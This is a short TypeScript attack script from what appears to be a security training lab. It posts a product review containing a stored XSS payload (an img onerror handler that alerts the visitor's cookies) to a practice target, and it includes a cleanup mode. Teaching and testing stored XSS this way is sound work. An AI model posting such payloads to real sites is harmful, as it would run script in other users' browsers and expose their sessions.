// Day 6 · Break it: a review that runs a script in every visitor's browser.
// Usage: npm run attack:day06-stored-xss            posts the review
//        npm run attack:day06-stored-xss -- --clean  deletes it again
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";
import { BASE_URL } from "../checks/lib/target";

const PRODUCT = 12;
const PAYLOAD = `Great product! <img src=x onerror="alert('XSS! Your cookies: ' + document.cookie)">`;

async function main() {
  start("Day 6 · Stored XSS in reviews");
  const b = await loginAs("userB");
  if (process.argv.includes("--clean")) {
    const reviews = await request(`/api/products/${PRODUCT}/reviews`);
    for (const r of reviews.json ?? []) if (String(r.body).includes("onerror")) await request(`/api/reviews/${r.id}`, { method: "DELETE", session: b });
    console.log("Deleted the XSS review(s).");
    process.exit(0);
  }
  const reply = await request(`/api/products/${PRODUCT}/reviews`, { method: "POST", body: { rating: 5, body: PAYLOAD }, session: b });
  console.log(`User B posted a review → ${reply.status}`);
  console.log(`Now open ${BASE_URL}/products/${PRODUCT} in your browser (logged in as anyone).`);
  console.log("If an alert pops up showing your cookies, the review's HTML ran as code.");
  console.log("Clean up afterwards: npm run attack:day06-stored-xss -- --clean");
  process.exit(0);
}

main();
